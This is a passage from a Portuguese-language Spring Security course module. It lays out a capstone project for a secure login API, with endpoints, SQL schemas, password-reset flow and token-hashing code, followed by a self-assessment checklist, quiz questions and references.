| RS6 | Cabeçalhos de segurança (CSP, nosniff, frame-ancestors, HSTS) | 10 |
| RS7 | **Nenhum segredo** no repositório; JWT secret/chaves por variável de ambiente | 4, 10 |
| RS8 | DTOs de entrada/saída; **nunca** entidade exposta; **sem mass assignment** | 8, 11 |
| RS9 | Erros em `ProblemDetail`, sem vazar detalhes internos | 10 |
| RS10 | Logs de auditoria (login, falha, troca de senha, ação admin), sem dados sensíveis | 10 |

### Endpoints sugeridos

```text
POST   /api/auth/cadastro            público
POST   /api/auth/login               público
POST   /api/auth/refresh             público (envia refresh token)
POST   /api/auth/logout              autenticado
POST   /api/auth/esqueci-senha       público (sempre responde 202)
POST   /api/auth/redefinir-senha     público (token de uso único)
GET    /api/eu                       USER ou ADMIN
PUT    /api/eu                       USER ou ADMIN (só o próprio)
PUT    /api/eu/senha                 autenticado (exige senha atual)
GET    /api/admin/usuarios           ADMIN
PATCH  /api/admin/usuarios/{id}/papeis    ADMIN
PATCH  /api/admin/usuarios/{id}/ativo     ADMIN
```

### Modelo de dados (migrations Flyway)

```sql
create table usuario (
  id            bigint generated always as identity primary key,
  email         varchar(180) not null,
  senha_hash    varchar(100) not null,
  ativo         boolean      not null default true,
  token_version integer      not null default 0,
  falhas_login  integer      not null default 0,
  bloqueado_ate timestamptz,
  criado_em     timestamptz  not null default now(),
  constraint uk_usuario_email unique (email)
);

create table papel (
  id   bigint generated always as identity primary key,
  nome varchar(40) not null unique
);
insert into papel(nome) values ('ADMIN'), ('USER');

create table usuario_papel (
  usuario_id bigint not null references usuario(id),
  papel_id   bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);

create table refresh_token (
  id          bigint generated always as identity primary key,
  usuario_id  bigint      not null references usuario(id),
  token_hash  varchar(64) not null unique,          -- SHA-256 do token (nunca o token puro)
  familia     uuid        not null,                 -- detecta reuso (rotação)
  expira_em   timestamptz not null,
  usado       boolean     not null default false,
  criado_em   timestamptz not null default now()
);

create table reset_senha (
  id          bigint generated always as identity primary key,
  usuario_id  bigint      not null references usuario(id),
  token_hash  varchar(64) not null unique,
  expira_em   timestamptz not null,                 -- ex.: 30 minutos
  usado       boolean     not null default false
);

create table auditoria (
  id         bigint generated always as identity primary key,
  usuario_id bigint,
  acao       varchar(60) not null,                  -- LOGIN_OK, LOGIN_FALHA, SENHA_TROCADA…
  ip         varchar(45),
  criado_em  timestamptz not null default now()
);
```

Por que guardar **hash** do refresh token e do token de recuperação: se o banco vazar, os tokens **não podem ser usados**, pelo mesmo motivo das senhas. Como são aleatórios e de alta entropia, **SHA-256** basta (BCrypt seria desnecessário).

### Fluxo da recuperação de senha (e as armadilhas)

```text
1. POST /esqueci-senha {email}
   → SEMPRE responde 202 "se o e-mail existir, enviaremos instruções" (não enumera)
   → se existe: gera token aleatório (≥128 bits), guarda só o HASH, expira em 30 min,
                envia link por e-mail (assíncrono, AFTER_COMMIT: Fase 4)
2. Usuário abre o link com o token
3. POST /redefinir-senha {token, novaSenha}
   → busca pelo hash, confere expiração e "usado"
   → grava novo hash BCrypt, marca token como usado, incrementa tokenVersion,
     revoga refresh tokens do usuário
4. (opcional) avisa por e-mail "sua senha foi alterada"
```

Geração do token seguro:

```java
String gerarToken() {
    byte[] bytes = new byte[32];
    new SecureRandom().nextBytes(bytes);                              // NÃO use Random/UUID previsível
    return Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
}

String hash(String token) {
    try {
        return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256")
            .digest(token.getBytes(StandardCharsets.UTF_8)));
    } catch (NoSuchAlgorithmException e) { throw new IllegalStateException(e); }
}
```

### Estrutura sugerida

```text
src/main/java/br/com/exemplo/seguranca
├─ config/        SecurityConfig, JwtConfig, CorsConfig, PropriedadesApp (@ConfigurationProperties)
├─ auth/          AuthController, AuthService, TokenService, RefreshTokenService, ResetSenhaService
├─ usuario/       Usuario, Papel, UsuarioRepository, UsuarioDetailsService, UsuarioController
├─ admin/         AdminController, AdminService
├─ ratelimit/     RateLimitFilter (Bucket4j + Redis)
├─ auditoria/     AuditoriaService, eventos (Spring Events)
└─ erro/          GlobalExceptionHandler (ProblemDetail), exceções de domínio
```

Use **eventos** (Fase 4) para auditoria e envio de e-mail, desacoplando o fluxo principal.

### Roteiro de implementação

1. **Base:** projeto, Postgres (docker-compose), Flyway, entidades e migrations.
2. **Cadastro e BCrypt**, com validação e mensagem uniforme.
3. **Login + JWT** (`TokenService`, `JwtEncoder/Decoder`) e a cadeia `STATELESS`.
4. **Resource Server**, conversor de authorities e regras por papel (`/api/admin/**`).
5. **Refresh com rotação** e logout; `tokenVersion`.
6. **Recuperação de senha** com token hasheado, expiração e uso único.
7. **Posse do dado** (`/api/eu`) e `@PreAuthorize` nos serviços administrativos.
8. **CORS, cabeçalhos, rate limit, auditoria** e tratamento de erros.
9. **Testes de segurança** (negativos) e *scan* de dependências/segredos.
10. **README** com variáveis de ambiente, decisões e ameaças consideradas.

### Critérios de aceite

- `USER` **não** acessa `/api/admin/**` (403), e sem token recebe 401.
- `USER` A **não** lê nem altera dados de `USER` B.
- Mesmo e-mail inexistente e senha errada devolvem **a mesma resposta**.
- Reutilizar um refresh token já usado **invalida a família inteira**.
- Após redefinir a senha, tokens antigos **param de funcionar**.
- O 6º login errado em 1 minuto devolve **429**.
- Nenhum segredo no Git (verificado com `gitleaks`).
- Nenhum erro devolve stack trace ou mensagem de banco.

### Extras (desafios)

- **2FA com TOTP** (aplicativo autenticador).
- **Login social** com Google/GitHub vinculado ao usuário local (tópico 6).
- Trocar o provedor local por **Keycloak** e transformar a API em *Resource Server* puro.
- **Chaves assimétricas (RS256)** com endpoint **JWKS** e rotação de chaves.
- Verificação de e-mail no cadastro (link de confirmação).
- **Auditoria** consultável por admin, com paginação e filtros.
- Verificar senhas vazadas via *Have I Been Pwned* (*k-anonymity*).

---

## Checklist de domínio

Marque apenas o que você consegue **explicar e demonstrar de memória**, sem consultar.

### Spring Security

- [ ] Descrevo a cadeia de filtros e o caminho de uma requisição até o controller.
- [ ] Configuro `SecurityFilterChain` com DSL de lambdas e termino com *deny by default*.
- [ ] Sei o que são `Authentication`, `AuthenticationManager`, `UserDetailsService` e `SecurityContext`.
- [ ] Diferencio sessão com estado e `STATELESS`, e sei quando usar cada uma.

### Autenticação, autorização e senhas

- [ ] Distingo 401 de 403 e mensagens que não enumeram usuários.
- [ ] Implemento `UserDetailsService` e login por endpoint com `AuthenticationManager`.
- [ ] Explico hash, salt e custo, e por que SHA-256 puro **não** serve para senhas.
- [ ] Uso `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` e migro algoritmos.
- [ ] Conheço o limite de 72 bytes do BCrypt e valido tamanho de senha.

### JWT, OAuth 2.0 e OIDC

- [ ] Explico header, payload e assinatura, e por que JWT **não** é criptografia.
- [ ] Diferencio HS256 de RS256/ES256 e escolho conforme a arquitetura.
- [ ] Implemento access + refresh token com **rotação** e estratégia de revogação.
- [ ] Valido `iss`, `aud` e `exp`, e fixo o algoritmo esperado.
- [ ] Desenho o fluxo **Authorization Code + PKCE** e explico `state`, `nonce` e PKCE.
- [ ] Sei quando usar *Client Credentials* e por que *Implicit* e *Password* são obsoletos.
- [ ] Distingo OAuth 2.0 (autorização) de OIDC (identidade) e **ID token** de **access token**.
- [ ] Identifico usuário externo por (`iss`, `sub`), não por e-mail.

### RBAC e permissões

- [ ] Explico `ROLE_` versus authority e evito `hasRole("ROLE_X")`.
- [ ] Modelo usuário, papel e permissão no banco.
- [ ] Uso `@EnableMethodSecurity`, `@PreAuthorize` e beans de autorização.
- [ ] Previno BOLA/IDOR filtrando pelo dono **na consulta**.
- [ ] Evito mass assignment com DTOs e nunca aceito o `clienteId` do cliente.

### CORS, CSRF e API

- [ ] Explico a Same-Origin Policy, o preflight e por que CORS **não** protege a API.
- [ ] Configuro CORS central com origens explícitas.
- [ ] Sei **quando** o CSRF é necessário (cookies) e quando pode ser desligado (Bearer).
- [ ] Defino cookies com `HttpOnly`, `Secure` e `SameSite`.
- [ ] Aplico rate limit, limites de tamanho e paginação máxima.
- [ ] Gerencio segredos fora do código e mascaro dados sensíveis em logs.

### OWASP

- [ ] Reconheço e corrijo SQL injection (parâmetros e *allowlist* de `ORDER BY`).
- [ ] Explico XSS, SSRF, desserialização insegura e *path traversal*, e suas defesas.
- [ ] Rodo *scan* de dependências e de segredos.
- [ ] Faço uma modelagem de ameaças simples (STRIDE).

### Projeto integrador

- [ ] Cadastro, login, refresh, logout, recuperação de senha e perfis funcionando.
- [ ] Todos os critérios de aceite de segurança verificados.
- [ ] README com variáveis, decisões e ameaças consideradas.
- [ ] Consigo explicar, de ponta a ponta, o que acontece em um `POST /api/auth/login`.

### Teste final: você consegue responder?

1. Qual a diferença entre 401 e 403, e quando cada um deve ser usado?
2. Por que o BCrypt gera hashes diferentes para a mesma senha e como a verificação ainda funciona?
3. Por que não se coloca dado sensível no payload de um JWT?
4. Como revogar um access token JWT antes de expirar? Quais os custos de cada estratégia?
5. Para que servem o `state`, o `nonce` e o PKCE?
6. Por que o ID token não deve ser enviado à API?
7. Por que desabilitar o CSRF é seguro numa API Bearer e perigoso com cookies?
8. O CORS protege a minha API de um acesso por `curl`? Por quê?
9. O usuário A consegue ler o pedido do usuário B? Onde na sua API isso é barrado?
10. Por que guardar só o **hash** do refresh token e do token de recuperação?

### Próximo passo

Com a API protegida, a **Fase 7 — Testes e qualidade de software** ensina a **provar que ela é segura e correta**: JUnit 5, Mockito, AssertJ, Spring Boot Test, **Spring Security Test**, MockMvc e **Testcontainers** com Postgres real. Os testes negativos de autorização que você começou aqui viram parte de uma suíte automatizada completa.

### Referências

- [Spring Security Reference](https://docs.spring.io/spring-security/reference/)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/) e [OWASP API Security Top 10](https://owasp.org/API-Security/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/) (senhas, JWT, CSRF, CORS…)
- [RFC 7519 (JWT)](https://www.rfc-editor.org/rfc/rfc7519), [RFC 6749 (OAuth 2.0)](https://www.rfc-editor.org/rfc/rfc6749), [RFC 7636 (PKCE)](https://www.rfc-editor.org/rfc/rfc7636)
- [OpenID Connect Core](https://openid.net/specs/openid-connect-core-1_0.html)
